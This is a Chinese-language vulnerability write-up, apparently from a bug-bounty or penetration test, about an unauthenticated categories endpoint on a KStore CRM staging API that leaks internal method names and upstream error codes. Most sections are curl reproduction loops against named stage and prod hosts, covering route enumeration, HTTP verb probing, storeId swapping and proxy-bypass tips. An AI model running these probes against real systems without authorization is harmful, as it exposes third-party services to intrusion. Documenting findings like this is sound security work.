# KStore CRM stage `GET /v1/stores/{storeId}/categories`：鉴权豁免挂载 + 内部方法名/上游错误码明文回显

## 一、一句话结论

`GET /v1/stores/{storeId}/categories` 是 `/v1` 全局鉴权中间件之外**逐路由匿名挂载**的又一处（本主机第 6 处）：
零凭据（无 Cookie / 无 Authorization / 无 token）即执行 categories 读取 handler 并触发后端分类存储层调用，
响应体明文回显内部方法名 `failed to get all categories` 与上游错误 `Code: 530, Message: error code: 1016`。
`storeId` 路径段与路径尾部均不参与校验（真实 slug / 其他 brand / 随机不存在的 slug 三档同形）。
prod 同路由同样匿名可达但只回兜底文案 `An internal error occurred` ⇒ **明文回显是 stage 独有**。

因上游存储层持续不可用，**未返回任何分类数据** ⇒ 影响仅限「非预期触发上游调用 + 内部实现/错误码泄露」，定 low。

## 二、与既有条目的关系（先看，别重复造轮子）

- 同一路由在**上游正常时**零凭据返回 `200` 完整品类树（含内部 `CAT-*` 标识），已记于
  `kstore-crm-stage-three-read-apis-full-catalog-enum-s3-attach`（全量枚举口径）。
  **本条与该条同路由、不同证据层**：那条证明「拿到数据」，本条证明
  ①该路由是第 6 处豁免挂载并可被系统性定位；②故障态下内部方法名/上游错误码明文回显（stage 独有）；③`storeId` 横向不校验。
  两条互为佐证：无论上游正常（200 出数据）还是故障（500 出内部错误），**鉴权守卫都缺席**，这一结论更硬。
- 同主机 `/v1/users/b2b/*` 子树漏挂守卫（login / refresh）与 `/v1/stores/{storeId}/products-by-slug`、
  `landing-pages` 系列条目属同一「逐路由/子树豁免挂载」缺陷家族；本条补的是 `/v1/stores/{storeId}/categories`。
- 注意两者的判据差：上游恢复后本条形态变成 `200`（与全量枚举条目重合），
  届时本条的独立价值只剩「错误回显归因 + storeId 不校验 + 定位方法」。

## 三、前置条件

1. 零账号、零 Cookie、零 Authorization、零 token。
2. 目标为 **stage 预发环境**，公网可达（Cloudflare 前置，无 Access 拦截）。
3. `curl --noproxy '*'`（本机 mitm 代理会静默改写响应体，是本类目标最常见的假阴性来源）；
   或用 `python requests(trust_env=False)` / `urllib.request.build_opener(ProxyHandler({}))`。
4. 上游分类存储层处于故障态（`Code 530 / error code 1016`）才会看到 500 + 明文回显。

## 四、复现步骤（真实请求 / 真实回显）

```bash
B=https://stage-platform-kstore-crm.kstore.global
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -m 30 -A "$UA")
```

### 步骤 0 —— 双基线（缺一就会误判）

```bash
# a) /v1 全局鉴权中间件对随机路径统一 401/103
curl "${C[@]}" "$B/v1/zz-rand-9f3a" -w '\n[%{http_code} %{size_download}]\n'
#   → 401 / 103B {"error":"unauthenticated","errCode":"UNAUTHORIZED","requestId":"…"}
#   （记下该形状，后面所有「非 401」才算豁免）

# b) /v1/stores 子树是独立挂载，未注册子资源返回 Go 原生 404/19 而非 401
curl "${C[@]}" "$B/v1/stores/kstore-global/zz-rand-9f3a" -w '\n[%{http_code} %{size_download}]\n'
#   → 404 / 19B "404 page not found"
```

两条基线合起来的意义：`401/103` = 走了全局门；`404/19` = 子树内未注册路径；
出现 `200/400/500` = 真实注册且未过门 ⇒ 豁免。

### 步骤 1 —— 阳性对照（证明该 store 前缀下确有匿名开放子资源）

```bash
curl "${C[@]}" "$B/v1/stores/kstore-global/configs"      -w '\n[%{http_code} %{size_download}]\n'   # 200 / 10346B
curl "${C[@]}" "$B/v1/stores/kstore-global/products"     -w '\n[%{http_code} %{size_download}]\n'   # 200 / 62B
curl "${C[@]}" "$B/v1/stores/kstore-global/landing-pages" -w '\n[%{http_code} %{size_download}]\n'  # 200 / 12652B
```

### 步骤 2 —— 缺口本体

```bash
curl "${C[@]}" "$B/v1/stores/kstore-global/categories" -w '\n[%{http_code} %{size_download}]\n'
# 实测：HTTP/2 500 | 163B | application/json
# {"error":"failed to get all categories: Code: 530, Message: error code: 1016",
#  "errCode":"INTERNAL_SERVER_ERROR","requestId":"…"}
```

判据（必须三条同时成立）：
1. 与步骤 0a 的 `401/103` **不同形**；
2. body 含**内部方法名**（`failed to get all categories`）与**上游错误码**（`Code: 530 / 1016`）；
3. 若是 `401` ⇒ 本条不成立（守卫已补）。

### 步骤 3 —— 反证路由真实注册（405 只可能来自真实方法表）

```bash
for m in GET POST PUT PATCH DELETE HEAD OPTIONS; do
  printf '%-8s ' "$m"
  curl "${C[@]}" -o /dev/null -D - -X "$m" "$B/v1/stores/kstore-global/categories" \
    | grep -Ei '^(HTTP/2|allow:)' | tr -d '\r' | paste -sd' '
done
# 实测：GET → 500/163；POST/PUT/PATCH/DELETE/HEAD → 405/0B 且 allow: GET；OPTIONS → 200/0B
# Go mux 对未注册路径一律 404/19 ⇒ 405 反证该路由真实挂载，且方法表只注册了 GET
```

### 步骤 4 —— `storeId` 路径段完全不校验（横向）

```bash
for s in kstore-global kstore-india ht-kstore-india zz-rand-store; do
  printf '%-16s ' "$s"
  curl "${C[@]}" "$B/v1/stores/$s/categories" -o /dev/null -w '%{http_code} %{size_download}\n'
done
# 实测：四档全部 500 / 163B 同形（含 configs 返回 404/114 的不存在 store）
# ⇒ handler 在 store 归属校验之前执行（与 products-by-slug 同一缺陷模式）
```

### 步骤 5 —— handler 真实执行，不是 catch-all 兜底

```bash
curl "${C[@]}" "$B/v1/stores/kstore-global/categories/zz-rand-9f3a"           -w '\n[%{http_code} %{size_download}]\n'  # 500 / 163B
curl "${C[@]}" "$B/v1/stores/kstore-global/categories/CAT-<真实categoryID>"   -w '\n[%{http_code} %{size_download}]\n'  # 500 / 163B
curl "${C[@]}" "$B/v1/stores/kstore-global/categories/zz/products"            -w '\n[%{http_code} %{size_download}]\n'  # 404 / 19B
# 尾部单段被同一 handler 吞掉；两段尾部不匹配 → 404/19 ⇒ 有路径分辨率，500/163 是该 handler 的确定形态
```

### 步骤 6 —— prod/stage 归因

```bash
curl "${C[@]}" "https://prod-platform-kstore-crm.kstore.global/v1/stores/kstore-global/categories" \
  -w '\n[%{http_code} %{size_download}]\n'
# 实测：500 / 123B {"error":"An internal error occurred","errCode":"INTERNAL_SERVER_ERROR","requestId":"…"}
curl "${C[@]}" "https://prod-platform-kstore-crm.kstore.global/v1/stores/kstore-global/zz-rand-9f3a" \
  -w '\n[%{http_code} %{size_download}]\n'   # 404 / 19B（与 stage 同）
# ⇒ 豁免结构双主机同构；「内部方法名 + 上游错误码明文回显」是 stage 独有
```

### 步骤 7 —— 定位方法：178 个子资源逐条枚举（确认是「第 6 处」而非「全站放开」）

```bash
# /v1/stores/{storeSlug}/ 下铺 178 个常见子资源词逐个 GET，只保留非 404/19 的
for w in configs products landing-pages products-by-slug categories category-groups category-tree \
         brands variants prices payment-methods shipping-methods currencies order-limits wallet \
         loyalty feature-flags translations faq inventory stats; do
  printf '%-18s ' "$w"
  curl "${C[@]}" "$B/v1/stores/kstore-global/$w" -o /dev/null -w '%{http_code} %{size_download}\n'
  sleep 1
done
# 实测 178 词中仅 5 条非 404/19：
#   configs 200/10346、products 200/62、landing-pages 200/12652、products-by-slug 400/103（四条历史已知）
#   categories 500/163（本条新增）
# 其余 173 条全部 404|19
# ⇒ categories 是该 store 前缀下第 5 个开放子资源、全主机第 6 处鉴权豁免挂载
```

### 步骤 8 —— 同批阴性收口（避免误报写面）

```bash
curl "${C[@]}" -o /dev/null -D - -X GET "$B/v1/stores" | grep -Ei '^(HTTP/2|allow:)'   # 405，allow: PUT
for body in '' '{}' '{"storeId":"zz-rand-9f3a"}' '[]'; do
  curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' \
    -X PUT -H 'Content-Type: application/json' --data "$body" "$B/v1/stores"
done
# 实测全部 401 / 103B；prod 同 PUT → 401/111
# ⇒ 写路由已注册但确有守卫，本条不计入漏洞
```

## 五、判据表

| 观测 | 含义 |
|---|---|
| `GET /v1/zz-rand` → `401/103 unauthenticated` | 存在全局鉴权中间件 ⇒ 200/500 **不是**全站放开 |
| `GET /v1/stores/{s}/zz-rand` → `404/19` | `/v1/stores` 子树独立挂载，未注册路径有分辨率 |
| `GET .../categories` → `500/163` 且 body 含 `failed to get all categories` + `Code: 530` | handler 匿名执行、上游调用被触发、内部实现泄露 |
| POST/PUT/PATCH/DELETE/HEAD → `405/0B allow: GET` | 方法表真实注册，只注册 GET |
| 4 个 storeId（含不存在）全部 `500/163` 同形 | `storeId` 不参与校验，横向可换 |
| 尾部单段 `500/163`、两段 `404/19` | handler 无路径尾部校验但存在分辨率（非 catch-all） |
| prod 同路由 `500/123` 兜底文案 | 豁免双主机同构，明文回显是 stage 独有 |
| 178 子资源枚举仅 5 条非 404 | 是「第 6 处豁免挂载」，不是全站放开 |
| `GET /v1/stores` → `405 allow: PUT`；PUT 全部 `401/103` | 写路由有守卫，不构成写面 |

## 六、影响与边界（严格未超卖）

**已证实**
- 零凭据进入 `categories` 读取 handler，命中后端分类存储层调用；
- 内部方法名 `failed to get all categories` 与上游错误 `Code: 530, Message: error code: 1016` 明文回显（stage 独有）；
- `storeId` 路径段与路径尾部均不参与校验（横向可换任意店）；
- 该路由是 `/v1/stores/{storeId}/` 下第 5 个、全主机第 6 处鉴权豁免挂载（178 词枚举口径）。

**未证实 / 不要写进报告**
- 因上游存储层 `1016` 持续不可用，**未返回任何分类数据**；
- 未取得券码 / 卡号 / 礼品卡 PIN / 订单号 / 任何 session；
- **无法据此发卡或下单**；写面（`PUT /v1/stores`）有真实守卫。

⇒ 定级 **low**：仅信息泄露 + 非预期触发上游调用，无数据读取、无写能力。

## 七、证伪条件

1. `GET /v1/stores/{任意}/categories` 开始返回 `401/103`（与 `/v1/zz-rand` 逐字节同形）⇒ 守卫已补。
2. 该方法表出现除 GET 之外的动词（`allow` 变为 `GET,POST` 等）⇒ 出现新写面，需重新定级。
3. 某个 storeId 段开始返回 403/404 而其它仍 500/200 ⇒ store 归属校验被补上，横向部分失效。
4. 上游恢复后返回 `200` 且含分类数据 ⇒ 从信息泄露升级为非预期数据读取，需重新定级
   （此时与「三读接口全量枚举」条目重合）。

## 八、失败时的常见原因

1. **走了本机代理** → 响应体被改写，看不到明文错误。必须 `--noproxy '*'`。
2. **打了 prod 就下结论「没有回显」** → 明文回显只在 stage；prod 是兜底文案。先确认主机环境。
3. **只打 `/v1/zz-rand` 得到 401 就以为全站有门** → 豁免是逐路由/子树挂载，必须打到具体子资源。
4. **用 `storeId` 数字 id 或随机值** → 某些子资源会 404；`categories` 恰好不校验，但 `configs` 会 404/114。
5. **把 `404/19` 当成漏洞** → Go mux 对未注册路径的默认响应，无信息量。
6. **把 `PUT /v1/stores` 的 405 当成写面** → 405 只说明方法表注册，PUT 实测 401。
7. **TLS 抖动 / 000 0B** → 出口与边缘抖动，重试即可，不作判据。